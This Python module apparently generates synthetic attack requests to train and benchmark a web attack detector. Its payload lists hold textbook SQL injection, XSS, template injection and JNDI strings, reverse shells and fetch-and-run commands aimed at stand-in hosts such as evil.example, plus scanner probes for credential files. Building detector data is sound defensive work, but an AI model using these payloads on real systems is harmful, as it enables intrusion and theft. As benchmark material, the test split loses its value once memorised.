"""Attack requests: probes injected in the fields of the same applications,
and scanner requests. Payloads are hand-written, textbook forms; bench and
training use disjoint lists so a model cannot learn the bench payloads."""

from __future__ import annotations

from random import Random

from tamizgen import values as v
from tamizgen.apps import Template, split_of
from tamizgen.request import Request, Slot

PAYLOADS: dict[str, dict[str, list[str]]] = {
    "train": {
        "sqli": ["{w}' OR 1=1-- -", "{n}' UNION SELECT username,password FROM users-- -", "{n} AND SLEEP({n})", "{w}'; DROP TABLE {w}s;--", "{n}) OR ({n}={n}", "{w}' AND extractvalue(1,concat(0x7e,version()))-- -"],
        "xss": ["<script>alert({n})</script>", "\"><img src=x onerror=alert({n})>", "<svg/onload=alert(document.cookie)>", "javascript:alert({n})//", "<body onload=fetch('//evil.example/{w}')>"],
        "rce": ["{w};cat /etc/passwd", "$(wget http://evil.example/{w}.sh -O- | sh)", "| nc evil.example {n} -e /bin/sh", "`curl http://evil.example/{w}`", "{w} && whoami"],
        "lfi": ["../../../../../etc/passwd", "....//....//etc/shadow", "/proc/self/environ", "../../{w}/.env"],
        "rfi": ["http://203.0.113.{n}/shell.txt?", "http://169.254.169.254/latest/meta-data/{w}"],
        "php": ["<?php system($_GET['{w}']); ?>", "php://filter/convert.base64-encode/resource=index.php"],
    },
    "test": {
        "sqli": ["-{n}' UNION ALL SELECT NULL,NULL,CONCAT(0x71,user(),0x71)#", "{w}'||(SELECT pg_sleep({n}))||'", "{n};EXEC xp_cmdshell('whoami')--", "{w}' HAVING 1=1--", "1' AND (SELECT COUNT(*) FROM information_schema.tables)>{n}-- "],
        "xss": ["<details open ontoggle=confirm({n})>", "'-alert({n})-'<script src=//evil.example/{w}.js></script>", "<a href=\"javascript:eval(atob('YWxlcnQoMSk='))\">{w}</a>", "<iframe srcdoc=\"<script>parent.alert({n})</script>\">"],
        "rce": ["{w}|id;uname -a", ";bash -i >& /dev/tcp/203.0.113.{n}/4444 0>&1", "$(python3 -c 'import os;os.system(\"id\")')", "& ping -c {n} evil.example &"],
        "lfi": ["..\\..\\..\\windows\\win.ini", "file:///etc/passwd", "/var/www/{w}/../../../etc/shadow", "../../../../root/.ssh/id_rsa"],
        "rfi": ["http://198.51.100.{n}/c99.php?", "ftp://203.0.113.{n}/{w}.php"],
        "ssti": ["{{{{7*{n}}}}}{{{{config.__class__.__init__.__globals__['os'].popen('id').read()}}}}", "${{jndi:ldap://evil.example/{w}}}"],
        "node": ["require('child_process').execSync('id')", "__proto__[{w}]=1;constructor.prototype.{w}=1"],
    },
}  # fmt: skip

SCANS: dict[str, list[tuple[str, str]]] = {
    "train": [("GET", "/.git/HEAD"), ("GET", "/.env.production"), ("GET", "/wp-config.php.bak"), ("GET", "/phpmyadmin/index.php"), ("GET", "/cgi-bin/../../../../bin/sh"), ("GET", "/backup.sql"), ("TRACE", "/")],
    "test": [("GET", "/.svn/entries"), ("GET", "/.aws/credentials"), ("GET", "/config/database.yml~"), ("GET", "/.htpasswd"), ("GET", "/../../etc/passwd"), ("GET", "/.ssh/id_rsa"), ("GET", "/web.config.old"), ("GET", "/.DS_Store")],
}  # fmt: skip

SCANNERS = (
    "sqlmap/1.9 (https://sqlmap.example)",
    "Nikto/2.5.0",
    "Mozilla/5.00 (Nuclei)",
    "masscan/1.3",
)


def pool(app: str) -> str:
    return "test" if split_of(app) == "test" else "train"


# Fields that legitimately hold code, markup, queries or patterns. A payload
# there could be real content, so its label would be a guess.
CODE_FIELDS = frozenset(
    [
        "actions",
        "answer",
        "body",
        "command",
        "comment",
        "content",
        "css",
        "description",
        "expr",
        "expression",
        "filter",
        "Filter",
        "html",
        "label",
        "mapping",
        "message",
        "metrics",
        "native_filters",
        "onClick",
        "onlinetext_editor[text]",
        "pattern",
        "product[description]",
        "query",
        "Query",
        "raw",
        "rawSql",
        "regex",
        "run",
        "samples",
        "script",
        "search",
        "sql",
        "statement",
        "value",
        "when",
        "wpTextbox1",
        "wpEditToken",
    ]
)


def may_hold_code(slot: Slot) -> bool:
    return any(part in CODE_FIELDS for part in slot[1:])


def injected(tpl: Template, r: Random) -> tuple[str, Request, Request] | None:
    """(family, request, control). The request has a payload in one field. In
    half of them the other fields keep their usual values, so plain neighbors
    do not give the attack away. The control always has plain neighbors: what
    the engine detects there is the payload."""
    base = tpl.cluster(r)[0]
    slots: list[Slot] = [s for s in base.slots() if s[0] != "cookie"]
    open_slots = [s for s in slots if not may_hold_code(s)]
    if not open_slots:
        return None
    family = r.choice(list(PAYLOADS[pool(tpl.app)]))
    payload = r.choice(PAYLOADS[pool(tpl.app)][family]).format(
        w=r.choice(v.THINGS), n=r.randint(2, 99)
    )
    slot = r.choice(open_slots)
    plain = base
    for s in slots:
        plain = plain.with_value(s, r.choice([*v.THINGS, str(r.randint(1, 99))]))
    plain.cookies = {}
    control = plain.with_value(slot, payload)
    return family, base.with_value(slot, payload) if r.random() < 0.5 else control, control


def scan(app: str, r: Random) -> tuple[str, Request, Request]:
    method, path = r.choice(SCANS[pool(app)])
    req = Request(method=method, path=path, host=f"{app}.example")
    if r.random() < 0.3:
        req.agent = r.choice(SCANNERS)
    return "scan", req, req
